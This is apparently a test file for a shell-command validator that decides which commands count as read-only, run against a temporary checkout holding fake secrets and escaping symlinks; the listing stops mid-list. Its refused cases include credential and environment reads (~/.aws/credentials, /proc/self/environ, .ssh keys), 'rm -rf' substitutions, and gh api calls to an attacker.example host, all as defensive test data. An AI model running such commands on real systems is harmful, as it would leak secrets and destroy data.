// oxlint-disable effecttsgo/node-builtin-import -- A real temp home and checkout, with symlinks, which the check reads synchronously.
import * as NodeChildProcess from "node:child_process";
import * as NodeFS from "node:fs";
import * as NodeOS from "node:os";
import * as NodePath from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vite-plus/test";

import {
  AWS_READ_ONLY_OPERATIONS,
  isReadOnlyShellCommand,
  unwrapShellInvocation,
} from "./readOnlyShell.ts";

// A hermetic home and checkout: nothing here reads the real home directory.
const base = NodeFS.realpathSync(NodeFS.mkdtempSync(NodePath.join(NodeOS.tmpdir(), "ro-shell-")));
const home = NodePath.join(base, "home");
const cwd = NodePath.join(base, "checkout");
const outside = NodePath.join(base, "outside");
const userdata = NodePath.join(home, ".ahrena-code", "userdata");
const options = { cwd, home } as const;

// A real repository: the check asks git which untracked files a search of the checkout would reach.
function initRepository(directory: string): void {
  NodeFS.mkdirSync(directory, { recursive: true });
  NodeChildProcess.execFileSync("git", ["init", "--quiet", directory], { stdio: "ignore" });
}

function touch(path: string, content = "x"): void {
  NodeFS.mkdirSync(NodePath.dirname(path), { recursive: true });
  NodeFS.writeFileSync(path, content);
}

const leaky = NodePath.join(base, "leaky");
const folder = NodePath.join(base, "folder");

beforeAll(() => {
  initRepository(cwd);
  initRepository(NodePath.join(home, "Workspace", "proj"));
  touch(NodePath.join(cwd, ".gitignore"), ".env\n");
  initRepository(leaky);
  touch(NodePath.join(leaky, "src", "a.ts"));
  touch(NodePath.join(leaky, "token.txt"));
  touch(NodePath.join(leaky, "nested", "notes.txt"));
  initRepository(NodePath.join(folder, "repoA"));
  initRepository(NodePath.join(folder, "repoB"));
  touch(NodePath.join(folder, "repoA", "a.txt"));
  touch(NodePath.join(folder, "repoB", "prod.yml"));
  touch(NodePath.join(cwd, "src", "a.ts"));
  touch(NodePath.join(cwd, "README.md"));
  touch(NodePath.join(cwd, "patterns.txt"));
  touch(NodePath.join(cwd, ".env"));
  touch(NodePath.join(cwd, ".git", "modules", "sub", "config"));
  touch(NodePath.join(cwd, ".git", "modules", "sub", "HEAD"));
  touch(NodePath.join(home, ".config", "gh", "hosts.yml"));
  touch(NodePath.join(outside, "data.txt"));
  NodeFS.symlinkSync(outside, NodePath.join(cwd, "link"));
  NodeFS.symlinkSync(outside, NodePath.join(cwd, "src", "esc"));
  touch(NodePath.join(home, "Workspace", "other", "x.txt"));
  touch(NodePath.join(home, "Workspace", "repoA", "x.txt"));
  NodeFS.symlinkSync(NodePath.join(outside, "data.txt"), NodePath.join(cwd, "linkfile"));
  NodeFS.symlinkSync(NodePath.join(base, "nowhere"), NodePath.join(cwd, "dangling"));
  NodeFS.symlinkSync(outside, NodePath.join(cwd, "~"));
  touch(NodePath.join(userdata, "logs", "app.log"));
  touch(NodePath.join(userdata, "logs", "token.log"));
  touch(NodePath.join(userdata, "attachments", "note.txt"));
  touch(NodePath.join(userdata, "state.sqlite"));
  touch(NodePath.join(home, ".aws", "credentials"));
  touch(NodePath.join(home, "notes.txt"));
  touch(NodePath.join(home, "Workspace", "proj", "a.txt"));
  touch(NodePath.join(home, "Workspace", "proj", ".env"));
  touch(NodePath.join(home, "Workspace", "proj", ".ssh", "id_rsa"));
  touch(NodePath.join(home, "Workspace", "proj", "server.pem"));
  NodeFS.symlinkSync(outside, NodePath.join(home, "Workspace", "proj", "escape"));
});

afterAll(() => {
  NodeFS.rmSync(base, { recursive: true, force: true });
});

describe("isReadOnlyShellCommand over untracked files and a folder of repositories", () => {
  it.each(["rg pw", "rg pw .", "rg --files"])(
    "#478/AC-2 refuses %j when its search reaches an untracked token.txt",
    (command) => {
      expect(isReadOnlyShellCommand(command, { cwd: leaky, home })).toBe(false);
    },
  );

  it("#478/AC-2 refuses cat of the same untracked file and accepts rg of a path it does not reach", () => {
    expect(isReadOnlyShellCommand("cat token.txt", { cwd: leaky, home })).toBe(false);
    expect(isReadOnlyShellCommand("rg pw src/a.ts", { cwd: leaky, home })).toBe(true);
    expect(isReadOnlyShellCommand("rg pw nested", { cwd: leaky, home })).toBe(true);
  });

  it("#478/AC-2 refuses rg of a directory when git cannot list it", () => {
    const fake = NodePath.join(base, "fake-git");
    touch(NodePath.join(fake, ".git", "HEAD"));
    touch(NodePath.join(fake, "a.ts"));
    expect(isReadOnlyShellCommand("rg pw", { cwd: fake, home })).toBe(false);
  });

  it.each([
    "cat repoB/prod.yml",
    "ls repoB",
    "git -C repoA diff . ../repoB/prod.yml",
    "git -C repoA status",
    "rg pw repoA",
    "ls",
    "rg pw",
  ])("#478/AC-2 refuses %j when the working directory is a folder of repositories", (command) => {
    expect(isReadOnlyShellCommand(command, { cwd: folder, home })).toBe(false);
  });

  it("#478/AC-2 reads the top level of the work tree from one of its subdirectories", () => {
    const sub = { cwd: NodePath.join(cwd, "src"), home };
    expect(isReadOnlyShellCommand("cat ../README.md", sub)).toBe(true);
    expect(isReadOnlyShellCommand("cat ../../outside/data.txt", sub)).toBe(false);
  });

  it.each([
    ".envrc",
    "terraform.tfstate",
    "terraform.tfstate.backup",
    "prod.tfvars",
    "prod.auto.tfvars.json",
    ".pgpass",
    ".dev.vars",
    "cert.pfx",
    "app.jks",
    "release.keystore",
    "kubeconfig",
    "my-Kubeconfig.yaml",
  ])("#478/AC-2 refuses cat of %j", (name) => {
    expect(isReadOnlyShellCommand(`cat extra/${name}`, options)).toBe(false);
  });
});

describe("isReadOnlyShellCommand", () => {
  it.each([
    "gh issue list -R o/r --milestone X",
    "gh issue list",
    "gh issue view 478 --repo o/r",
    "gh pr view 1 -R o/r",
    "gh pr list",
    "gh pr checks 3",
    "gh pr diff 3",
    "gh run list",
    "gh run view 12",
    "gh api repos/o/r/issues",
    "gh api repos/o/r/issues -X GET",
    "gh api --method=GET repos/o/r/issues",
    "pwd",
    "echo hello",
    "pwd && echo no",
    "aws ec2 describe-instances",
    "aws s3api list-buckets --region us-east-1",
    "aws ecs list-clusters",
    "aws logs describe-log-groups --log-group-name-prefix /aws",
    "aws sts get-caller-identity",
    "aws logs get-log-events --log-group-name g --log-stream-name s",
    "aws logs get-query-results --query-id q",
    "aws cloudwatch get-metric-data --metric-data-queries file.json",
    "aws cloudwatch get-metric-statistics --namespace N --metric-name m",
    "aws s3api get-bucket-location --bucket b",
    "aws iam get-account-summary",
    "aws --region us-east-1 ec2 describe-instances",
    "aws --profile dev --no-paginate ec2 describe-instances",
    "aws ec2 describe-instances --instance-ids i-1 --query 'Reservations[*]' --no-paginate",
    "aws ec2 describe-instances --region=us-east-1",
    "gh api 'repos/{owner}/{repo}/issues'",
    'echo "a*b"',
    "aws ec2 describe-instances --output json",
    "aws ec2 describe-instances --output=json",
    "aws ec2 describe-instances --query 'Reservations[*].Instances[*].InstanceId' --output text",
    "aws ec2 describe-instances --profile dev --region us-east-1 --color off",
    "aws ec2 describe-instances --cli-read-timeout 5 --cli-connect-timeout 5",
    "gh api user --jq .env",
    "gh api user --jq=.environment",
    "gh api user --jq .include",
    "gh api user --jq .ENV",
  ])("#478/AC-1 accepts %j", (command) => {
    expect(isReadOnlyShellCommand(command)).toBe(true);
  });

  it.each([
    // The only read root is the checkout.
    "ls",
    "ls -la src",
    "cat README.md",
    "cat src/a.ts | head",
    "cat src/not-yet-written.ts",
    "head -5 src/a.ts",
    "wc -l src/a.ts",
    "rg foo | wc -l",
    "rg foo",
    "rg foo src",
    "rg -n foo ./src",
    "rg -t ts foo",
    "rg -g '!*.ts' foo",
    "rg -g '!/abs/*.ts' foo src",
    "rg -A 3 foo src",
    "rg -e foo src",
    "rg -f patterns.txt src",
    "rg --file=patterns.txt src",
    "rg --files src",
    "rg -i --glob '!*.ts' foo src",
    "ls -I '*.log' src",
    "git status",
    "git show abc123",
    "git show HEAD:README.md",
    "git -C src log --oneline",
    "git -C src diff -- a.ts",
    "git -C src diff -- ../README.md",
    "git -C src status",
    "git -C . log -1",
    "git show HEAD:src/a.ts",
    "git diff . src",
    "git diff HEAD~1 -- src/a.ts",
    "git diff HEAD~1",
    "git diff main..HEAD",
    "git diff HEAD~1 -- src/a.ts README.md",
    "git log -n 5 -- src",
    "rg -n foo src | head",
    "rg -g '!*.min.js' foo src",
    "ls && pwd; cat src/a.ts || echo no",
    // The first word of rg is the pattern, whatever it looks like.
    "rg /etc/passwd src",
    "rg '~/x' src",
  ])("#478/AC-1 accepts %j inside the checkout", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(true);
  });

  // The reduced scope: no extra read root, no grep, no git beyond log, show, status and diff, and no
  // describe or list operation outside the closed list.
  it.each([
    "ls ~/.ahrena-code/userdata/logs",
    "ls -la ~/.ahrena-code/userdata/logs",
    "cat ~/.ahrena-code/userdata/logs/app.log",
    "tail -n 5 ~/.ahrena-code/userdata/logs/app.log",
    "head -5 ~/.ahrena-code/userdata/logs/app.log",
    "wc -l ~/.ahrena-code/userdata/logs/app.log",
    "ls ~/.ahrena-code/userdata/attachments",
    "cat ~/.ahrena-code/userdata/attachments/note.txt",
    "ls ~/Workspace/proj",
    "cat ~/Workspace/proj/a.txt",
    "ls -la ~/Workspace",
    "ls /var/log",
    "rg foo ~/Workspace/proj",
    "git -C ~/Workspace/proj status",
    "grep foo src/a.ts",
    "grep -A 2 foo src/a.ts",
    "grep -e foo src",
    "grep -f patterns.txt src/a.ts",
    "grep -d read foo src/a.ts",
    "grep foo",
    "ls | grep foo",
    "git ls-files",
    "git rev-parse HEAD",
    "git config --get user.name",
    "git config --get user.email",
    "git branch",
  ])("#478/AC-2 refuses %j now that the read roots and the commands are narrowed", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
    expect(isReadOnlyShellCommand(command, { home })).toBe(false);
  });

  it.each(["git status", "git log -1", "git show HEAD:README.md"])(
    "#478/AC-2 refuses %j when no checkout is known",
    (command) => {
      expect(isReadOnlyShellCommand(command, { home })).toBe(false);
      expect(isReadOnlyShellCommand(command)).toBe(false);
    },
  );

  // Argos round 11, finding 1: git compares the paths outside a work tree as two files (an implicit
  // --no-index) when one of them lies outside it. The checkout of these cases sits in ~/Workspace.
  describe("a checkout inside ~/Workspace", () => {
    const workspaceOptions = { cwd: NodePath.join(home, "Workspace", "proj"), home } as const;

    it.each(["git diff . ../other", "git diff --stat . ../other", "git -C .. diff repoA other"])(
      "#478/AC-2 refuses %j, which git would read as a comparison of two paths outside the work tree",
      (command) => {
        expect(isReadOnlyShellCommand(command, workspaceOptions)).toBe(false);
      },
    );

    it.each([
      "ls ../other",
      "cat ../other/x.txt",
      "rg foo ..",
      "git -C .. status",
      "git log -- ../other",
    ])("#478/AC-2 refuses %j, a path beside the checkout", (command) => {
      expect(isReadOnlyShellCommand(command, workspaceOptions)).toBe(false);
    });

    it.each(["cat a.txt", "ls ~/Workspace/proj", "git diff . a.txt", "git status"])(
      "#478/AC-1 accepts %j, inside the checkout",
      (command) => {
        expect(isReadOnlyShellCommand(command, workspaceOptions)).toBe(true);
      },
    );
  });

  // Argos round 11, finding 2: with `-C DIR` git reads a relative operand inside DIR, so it is judged
  // there, after the links of DIR are resolved, and not against the working directory.
  it.each([
    "git -C src diff esc/data.txt .",
    "git -C src diff -- esc/data.txt",
    "git -C src log -- esc",
    "git -C src show esc/data.txt",
    "git -C src diff esc .",
    "git -C src log -- ../..",
  ])("#478/AC-2 judges the operand of %j inside the -C directory", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
  });

  // Argos round 11, finding 3: a submodule keeps its configuration, and so its remote URLs, below
  // `.git/modules`.
  it.each([
    "cat .git/modules/sub/config",
    "cat ./.git/modules/sub/config",
    "head -5 .git/modules/sub/config",
    "tail .git/modules/sub/config",
    "wc -l .git/modules/sub/config",
    "ls .git/modules",
    "ls .git/modules/sub",
    "rg url .git/modules/sub/config",
    "rg url .git/modules",
    "cat .git/HEAD",
    "cat .git/modules/sub/HEAD",
    "ls src/../.git/modules/sub",
    "git show HEAD:.git/modules/sub/config",
    "git diff -- .git/modules/sub/config",
    "git log -- .git/modules",
  ])("#478/AC-2 refuses %j, a path below .git", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
  });

  it.each([".gitignore", ".github/workflows/x.yml", ".gitattributes"])(
    "#478/AC-1 does not take %j for a .git segment",
    (path) => {
      expect(isReadOnlyShellCommand(`git log -- ${path}`, options)).toBe(true);
    },
  );

  // Argos round 11, finding 4: describe and list operations are a closed list of service and
  // operation, and none of them returns a secret or an environment.
  it.each([
    "aws cognito-idp describe-user-pool-client --user-pool-id p --client-id c",
    "aws lambda list-functions",
    "aws lambda get-function-configuration --function-name f",
    "aws ecs describe-task-definition --task-definition t",
    "aws ecs describe-tasks --cluster c --tasks t",
    "aws ec2 describe-instance-attribute --instance-id i-1 --attribute userData",
    "aws ec2 describe-launch-template-versions --launch-template-id lt-1",
    "aws ssm describe-parameters",
    "aws ssm list-commands",
    "aws secretsmanager list-secrets",
    "aws secretsmanager describe-secret --secret-id x",
    "aws elasticbeanstalk describe-configuration-settings --application-name a --environment-name e",
    "aws iam list-access-keys",
    "aws iam list-service-specific-credentials",
    "aws kms list-keys",
    "aws batch describe-job-definitions",
    "aws codebuild batch-get-projects --names p",
    "aws ec2 describe-nothing-at-all",
  ])("#478/AC-2 refuses %j, which is not on the closed list", (command) => {
    expect(isReadOnlyShellCommand(command)).toBe(false);
  });

  it.each(AWS_READ_ONLY_OPERATIONS)("#478/AC-1 accepts the listed operation aws %s", (entry) => {
    expect(isReadOnlyShellCommand(`aws ${entry}`)).toBe(true);
  });

  it("#478/AC-2 keeps every listed aws operation free of a secret-returning one", () => {
    const refused = [
      "cognito-idp describe-user-pool-client",
      "lambda list-functions",
      "lambda get-function-configuration",
      "ecs describe-task-definition",
      "ecs describe-tasks",
      "ec2 describe-instance-attribute",
      "ec2 describe-launch-template-versions",
    ];
    for (const entry of refused) expect(AWS_READ_ONLY_OPERATIONS).not.toContain(entry);
    for (const entry of AWS_READ_ONLY_OPERATIONS) {
      const [service = "", operation = ""] = entry.split(" ");
      expect(service).toMatch(/^[a-z0-9-]+$/);
      expect(operation).toMatch(/^(?:describe|list|get)-[a-z0-9-]+$/);
      expect(operation).not.toMatch(/token|credential|password|secret|login|access|key/);
    }
  });

  it.each([
    // Outside the roots.
    "cat ~/.aws/credentials",
    "cat /etc/passwd",
    "ls /etc",
    "ls ~",
    "ls ~/",
    "cat ~/notes.txt",
    "ls ~/.ahrena-code/userdata",
    "cat ~/.ahrena-code/userdata/state.sqlite",
    "ls ~/.ahrena-code",
    "cat /proc/self/environ",
    "ls /var",
    "ls /",
    "cat ../outside/data.txt",
    "cat src/../../outside/data.txt",
    "cat README.md /etc/passwd",
    "cat ~root/x",
    "cat ~nobody/x",
    "head -5 ~/notes.txt",
    "wc -c /etc/hosts",
    "grep -n foo /etc/hosts",
    "grep -r foo /",
    "grep -r foo ~",
    "grep foo README.md /etc/hosts",
    "rg foo /etc",
    "rg foo ~",
    "rg foo ..",
    "rg --files /",
    "echo x | rg . /",
    // A secret name, even inside a root.
    "cat ~/.ahrena-code/userdata/logs/token.log",
    "cat ~/Workspace/proj/.env",
    "cat .env",
    "ls ~/Workspace/proj/.ssh",
    "cat ~/Workspace/proj/.ssh/id_rsa",
    "cat ~/Workspace/proj/server.pem",
    "cat src/credentials.json",
    "cat src/secrets.yaml",
    "cat src/api.key",
    "cat src/store.p12",
    "cat src/id_ed25519",
    "cat src/.netrc",
    "cat src/.npmrc",
    "cat src/.pypirc",
    "cat .aws/config",
    "cat src/.gnupg/x",
    "cat .env.local",
    "grep foo .env",
    "rg -f .env foo",
    // A symlink that leaves the roots.
    "cat link/data.txt",
    "ls link",
    "cat linkfile",
    "cat ~/Workspace/proj/escape/data.txt",
    "ls src/../link",
    "cat dangling",
    "cat '~/data.txt'",
    "cat link/new-file.txt",
    "rg foo link",
    "grep -r foo link",
  ])("#478/AC-2 refuses %j outside the read roots or under a secret name", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
  });

  it.each([
    "ls",
    "cat src/a.ts",
    "ls src",
    "rg foo",
    "grep -r foo",
    "cat 'x'",
    "head -5 README.md",
  ])("#478/AC-2 refuses the relative read %j when no checkout is known", (command) => {
    expect(isReadOnlyShellCommand(command, { home })).toBe(false);
    expect(isReadOnlyShellCommand(command)).toBe(false);
  });

  it.each(["/", home, NodePath.dirname(home)])(
    "#478/AC-2 refuses to read the working directory %j when it contains the home",
    (directory) => {
      expect(isReadOnlyShellCommand("ls", { cwd: directory, home })).toBe(false);
      expect(isReadOnlyShellCommand("rg foo", { cwd: directory, home })).toBe(false);
    },
  );

  it("#478/AC-2 refuses a working directory that does not exist", () => {
    expect(isReadOnlyShellCommand("ls", { cwd: NodePath.join(base, "missing"), home })).toBe(false);
  });

  it.each([
    // Recursion and following links out of the roots.
    "grep -R foo src",
    "grep -R foo",
    "grep -rR foo src",
    "grep -nR foo src",
    "grep --dereference-recursive foo src",
    "grep --dereference foo src",
    "rg -L foo",
    "rg -L foo src",
    "rg -nL foo src",
    "rg --follow foo",
    "rg --follow foo src",
    "rg --foll foo",
    "grep -d recurse foo src",
    "grep -d rec foo src",
    "grep -d re foo src",
    "grep -drec foo src",
    "grep -drecurse foo src",
    "grep -nd rec foo src",
    "grep -nd recurse foo src",
    "grep --directories=recurse foo src",
    "grep --directories=rec foo src",
    "grep --directories rec foo src",
    "grep --directories= foo src",
    "grep --dir=recurse foo src",
    "grep --dir=rec foo src",
    "grep --d=rec foo src",
    "grep -d foo",
    "grep -D read foo src",
    "grep --devices=read foo src",
    // A grep or rg that names a program, a config or a file list it cannot be checked against.
    "rg --pre ./x foo",
    "rg --pre-glob '*.x' foo",
    "rg --hostname-bin ./x foo",
    "rg --ignore-file x foo",
    "rg -z foo",
    "rg --search-zip foo",
    "rg --bogus foo",
    "grep --bogus foo src",
    "grep -V",
    "grep",
    "rg",
    // jq on its own, find, and every command outside the closed list.
    "jq .a f.json",
    "jq -n '.a + 1'",
    "jq -r .a src/a.ts",
    "find . -name '*.ts'",
    "find src",
    "find . -exec rm {} \\;",
    "awk '{print}' README.md",
    "sed -n 1p README.md",
    "strings README.md",
    "less README.md",
    "xxd README.md",
    "stat README.md",
    "du -a .",
    "tree",
    // An option no table knows is refused, never guessed.
    "cat --bogus README.md",
    "cat -Z README.md",
    "ls -L",
    "ls -H",
    "ls --bogus",
    "head --bogus README.md",
    "head -n",
    "tail -f README.md",
    "tail -F README.md",
    "tail --follow README.md",
    "tail --follow=name README.md",
    "tail --retry README.md",
    "wc --files0-from=patterns.txt",
    "wc --files0-from patterns.txt",
    // A filter that reaches the process environment, whitespace and comments included.
    "gh api user --jq '$ ENV'",
    "gh api user --jq '$  ENV.PATH'",
    "gh api user --jq '$\tENV'",
    "gh api user --jq '$\nENV'",
    "gh api user --jq '$#c\nENV'",
    'gh api user --jq="$ ENV"',
    "gh api user -q '$ ENV'",
    "gh api user -q'$ ENV'",
    "gh issue list --jq '. as $x | $ ENV'",
    "gh api user --jq '.[] | env'",
    "gh api user --jq '\"\\(env)\"'",
    "gh api user --jq 'env'",
    "gh api user --jq 'ENV'",
    "git diff --no-index /etc/passwd /dev/null",
    "git diff --no-index ~/.aws/credentials README.md",
    "git diff --no-i a b",
  ])("#478/AC-2 refuses %j", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
  });

  it.each([
    "gh issue create",
    "gh issue list --web",
    "gh issue comment 1 -b x",
    "gh pr merge 1",
    "gh issue list -R",
    "gh api -X POST repos/o/r/issues",
    "gh api --method PATCH repos/o/r/issues/1",
    "gh api repos/o/r/issues -XPOST",
    "gh api repos/o/r/issues -f title=x",
    "gh api repos/o/r/issues -F title=x",
    "gh api repos/o/r/issues --field title=x",
    "gh api repos/o/r/issues --raw-field title=x",
    "gh api repos/o/r/issues --input body.json",
    "gh api graphql",
    "ls > file",
    "ls>file",
    "cat a >> b",
    "ls &> out",
    "cat a <<< b",
    "cat <<EOF",
    "ls | tee out",
    "find . -exec rm {} \\;",
    "find . -delete",
    "find . -fprint out",
    "echo $(rm -rf x)",
    "echo `rm -rf x`",
    'echo "$(rm -rf x)"',
    'echo "$HOME"',
    "cat <(ls)",
    "(ls)",
    "{ ls; }",
    "ls &",
    "curl https://example.com",
    "rm x",
    "/bin/ls",
    "git push",
    "git config user.name x",
    "git -c core.pager=x log",
    "git --git-dir=/x log",
    "git diff --output=out",
    "git diff --out=out",
    "git diff --ext-diff",
    "git branch",
    "git branch -D x",
    "rg --pre ./x foo",
    "rg --pre-glob '*.x' foo",
    "tail -f log",
    "aws s3 cp a b",
    "aws s3api get-object --bucket b --key k out",
    "aws ec2 describe-instances --outfile out",
    "aws ec2 describe-instances --endpoint-url http://x",
    `aws ssm get-parameter --cli-input-json '{"Name":"/prod/db","WithDecryption":true}'`,
    "aws ssm get-parameter --cli-input-json=file://in.json",
    "aws ssm get-parameter --cli-input-json file://in.json",
    "aws ssm get-parameter --cli-input-js file://in.json",
    "aws ssm get-parameters-by-path --path /prod --cli-input-yaml 'WithDecryption: true'",
    "aws ssm get-parameters-by-path --path /prod --cli-input-yaml file://in.yaml",
    "aws ssm get-parameters-by-path --path /prod --cli-input-ya file://in.yaml",
    "aws secretsmanager get-secret-value --secret-id x",
    "aws ec2 run-instances",
    "ls; rm x",
    "ls | sh",
    "ls\nrm x",
    "FOO=1 ls",
    "echo 'unterminated",
    "ls \\",
    "ls && ",
    "ls;",
    "# ls",
    "",
    "   ",
    "gh api {--method=POST,repos/o/r/issues} {-ftitle=x,-q.id}",
    "find . {-delete,-print}",
    "rg {--pre=sh,x} .",
    "git log -1 {--output=/tmp/pwn,HEAD}",
    "find *",
    "rg x *",
    "ls f?",
    "ls [a-z]*",
    "gh api --hostname attacker.example 'x?d=1'",
    "gh api --hostname=attacker.example repos/o/r",
    "gh issue list --hostname attacker.example",
    "gh api https://attacker.example/x",
    "gh api 'repos/o/r?u=http://x'",
    "gh issue list -R attacker.example/o/r",
    "gh issue list --repo=attacker.example/o/r",
    "aws s3api get-object-torrent --bucket b --key k out",
    "aws iot-data get-thing-shadow --thing-name t out",
    "aws kinesis-video-media get-media --stream-name s out",
    "aws ebs get-snapshot-block --snapshot-id s --block-index 0 --block-token t out",
    "aws codeartifact get-package-version-asset --domain d --repository r --format npm --package p --package-version 1 --asset a out",
    "aws ec2 describe-instances --no-paginate out",
    "aws s3api list-buckets --region us-east-1 out",
    "aws eks get-token --cluster-name c",
    "aws sso get-role-credentials --role-name r --account-id a --access-token t",
    "aws lightsail get-instance-access-details --instance-name i",
    "aws ecr get-login",
    "aws ecr get-login-password",
    "aws kms list-keys",
    "aws sagemaker-geospatial get-tile --arn a --image-assets b --target TILE --x 1 --y 1 --z 1 --image-mask /tmp/out.bin",
    "aws sagemaker-geospatial get-tile --arn a --image-assets b --target TILE --x 1 --y 1 --z 1 --no-image-mask /tmp/out.bin",
    "gh api -X GET -X DELETE repos/o/r/git/refs/heads/main",
    "gh api --method GET --method PUT repos/o/r/issues/1/lock",
    "gh api -XGET -XDELETE repos/o/r/git/refs/heads/main",
    "gh api --method=GET --method=DELETE repos/o/r/git/refs/heads/main",
    "gh api -X GET --method DELETE repos/o/r/git/refs/heads/main",
    "gh api --meth DELETE repos/o/r/git/refs/heads/main",
    "aws ec2 describe-instances --endpoint http://attacker.example",
    "aws ec2 describe-instances --endpoint-u=http://x",
    "aws ec2 describe-instances --deb",
    "aws ssm get-parameters-by-path --path / --with-dec",
    "aws ec2 describe-instances --outf out",
    "aws ec2 describe-instances --outfile out",
    "aws ec2 describe-instances --output-file out",
    "aws ec2 describe-instances --out out",
    "aws ec2 describe-instances --output json --outf out",
    "jq -n env",
    "jq -n '$ENV'",
    "jq -n '$ENV.PATH'",
    "jq -n 'env | keys'",
    "jq -n 'env.HOME'",
    "jq --null-input '$ENV' ",
    "aws ec2 describe-instances --no-pag out",
    "aws ec2 describe-instances --no-sign out",
    "tail --fo log",
    "tail --f log",
    "tail --foll=name log",
    "tail -F log",
    "tail --retry log",
    "tail -5f log",
    "tail +5f log",
    // Only the allowlisted get operations read; any other get is refused.
    "aws ec2 get-console-output --instance-id i",
    "aws iam get-role --role-name r",
    "aws ssm get-parameter --name /x",
    "aws s3api get-bucket-policy --bucket b",
    "aws lambda get-function --function-name f",
    "aws cloudwatch get-metric-widget-image --metric-widget w",
    // An allowlisted operation name under another service is not the allowlisted operation.
    "aws ec2 get-caller-identity",
    "aws s3api get-log-events --bucket b",
    // A get that writes a file through an outfile positional.
    "aws sts get-caller-identity out",
    "aws logs get-log-events --log-group-name g --log-stream-name s out",
    "aws logs get-log-events --log-group-name g --outfile out",
    // An unknown option before the operation must not move the operation token: the real CLI
    // reads `get-object` as the operation and `list-buckets` as its outfile.
    "aws s3api --foo get-object list-buckets",
    "aws s3api --dry-run get-object describe-x",
    "aws ec2 --foo describe-instances",
    "aws --foo ec2 describe-instances",
    "aws --region ec2 describe-instances",
    "aws -x ec2 describe-instances",
    // A file:// or fileb:// value reads a local file into the request, as a value or after "=".
    "aws ec2 describe-instances --filters file:///etc/passwd",
    "aws ec2 describe-instances --filters=file:///etc/passwd",
    "aws ec2 describe-instances --filters fileb://local.bin",
    "aws ec2 describe-instances --filters=fileb://local.bin",
    "aws s3api list-buckets --query file://q.jmespath",
    "aws --query file://q.jmespath ec2 describe-instances",
    "aws --query=file://q.jmespath ec2 describe-instances",
    // A gh jq filter that reads the process environment, in every spelling gh accepts.
    "gh api user --jq env",
    "gh api user --jq=env",
    "gh api user -q env",
    "gh api user -qenv",
    "gh issue list -q '$ENV'",
    "gh issue list --jq '$ENV.PATH'",
    "gh api user --jq '. | env'",
    "gh api user --jq '\"x\" | env.HOME'",
    // Commands that print the process environment are not on the allow list.
    "env",
    "env -i",
    "env FOO=bar",
    "env -u HOME",
    "env ls",
    "printenv",
    "printenv HOME",
    "export",
    "export -p",
    "set",
    "FOO=1 env",
    "ls && env",
    "cat f | printenv",
    // The environment of a process, read as a file, by every reader and every spelling of the path.
    "cat /proc/self/environ",
    "cat /proc/1/environ",
    "cat /proc/thread-self/environ",
    "cat /proc/self/task/1/environ",
    "cat /proc//self/environ",
    "cat /proc/./self/environ",
    "cat /proc/self/../self/environ",
    "cat /proc/self/envi'ron'",
    "cat /proc/*/environ",
    "head -c 100 /proc/self/environ",
    "tail /proc/self/environ",
    "strings /proc/self/environ",
    "xxd /proc/self/environ",
    "od -c /proc/self/environ",
    "hexdump -C /proc/self/environ",
    "less /proc/self/environ",
    "more /proc/self/environ",
    "grep -a . /proc/self/environ",
    "grep -a --file=/proc/self/environ x",
    "rg -a . /proc/self/environ",
    "jq -R . /proc/self/environ",
    "wc -c /proc/self/environ",
    "ls | cat /proc/self/environ",
    // jq takes an inline filter only: no program from a file or stdin, no module path, no module
    // directive, in every spelling and abbreviation.
    "jq -f prog.jq",
    "jq -f prog.jq f.json",
    "jq --from-file prog.jq",
    "jq --from-file=prog.jq",
    "jq --from prog.jq",
    "jq --f prog.jq",
    "jq -nf prog.jq",
    "jq -rf prog.jq f.json",
    "jq -nf /dev/stdin",
    "echo env | jq -nf /dev/stdin",
    "echo env | jq -f /dev/stdin",
    "echo env | jq --from-file /dev/stdin",
    "jq -L lib .",
    "jq -Llib .",
    "jq -L/lib .",
    "jq -nL lib .",
    "jq --library-path lib .",
    "jq --library-path=lib .",
    "jq --lib lib .",
    `jq -n 'include "x"; .'`,
    `jq -n 'include"x"; .'`,
    `jq -n 'import "x" as x; .'`,
    `jq -n '.a | import "x" as x; .'`,
    `gh api user --jq 'include "x"; .'`,
    `gh api user -q 'import "x" as x; .'`,
    // A path through /proc, by any reader, spelling or position.
    "cat /proc/self/status",
    "cat /proc/self/cmdline",
    "cat /proc/self/maps",
    "cat /proc/1/cmdline",
    "cat /proc/self/cwd/x",
    "ls /proc",
    "ls /proc/self/fd",
    "cat /proc",
    "cat //proc/self/status",
    "cat /./proc/self/status",
    "cat /etc/../proc/self/status",
    "cat ../../../../proc/self/status",
    "wc -c /proc/1/cmdline",
    "grep -f /proc/self/status x",
    "grep --file=/proc/self/status x",
    "head -c 9 --foo=/proc/self/status",
    "git -C /proc log",
    "jq . /proc/self/status",
    "find /proc -name x",
    // stdin and file descriptors as a program or filter source.
    "cat /dev/stdin",
    "cat /dev/fd/0",
    "cat /dev/fd/3",
    "cat /dev/./fd/0",
    "cat /dev/../dev/stdin",
    "cat //dev//stdin",
    "head /dev/fd/0",
    "jq . /dev/stdin",
    "jq -n --from-file=/dev/fd/0",
    "grep -f /dev/stdin x",
    "echo env | cat /dev/stdin",
    // Recursion from the filesystem root, home, /proc or /sys is a read of files outside the checkout.
    "grep -ra . /proc/self/",
    "grep -ra . /",
    "rg -a . /proc/self",
    "grep -r foo /",
    "grep -R foo /",
    "grep -R foo /sys",
    "grep -rn foo /etc",
    "grep -nr foo /etc",
    "grep -ra foo /etc",
    "grep -rn foo ~",
    "grep -rn foo ~/dir",
    "grep -rn foo ~root",
    "grep -rn foo ..",
    "grep -rn foo ../x",
    "grep -rn foo src/../../x",
    "grep -rn foo src ../x",
    "grep -r -e foo /etc",
    "grep -rn --include x foo /etc",
    "grep -rn --file=/etc/x y",
    "grep -rnf/etc/x y",
    "grep -r foo -- /",
    "grep --recursive foo /",
    "grep --recursive foo ~",
    "grep --rec foo /",
    "grep --r foo /",
    "grep --dereference-recursive foo /",
    "grep --dereference-recursive foo ../x",
    "grep -d recurse foo /",
    "grep -drecurse foo /",
    "grep -nd recurse foo /",
    "grep --directories=recurse foo /",
    "grep --directories recurse foo /",
    "grep --dir=recurse foo /",
    "ls | grep -r foo /",
    // rg is recursive by default, so every path it names must stay inside the checkout.
    "rg foo /",
    "rg foo /etc",
    "rg foo ~",
    "rg foo ~/dir",
    "rg foo ..",
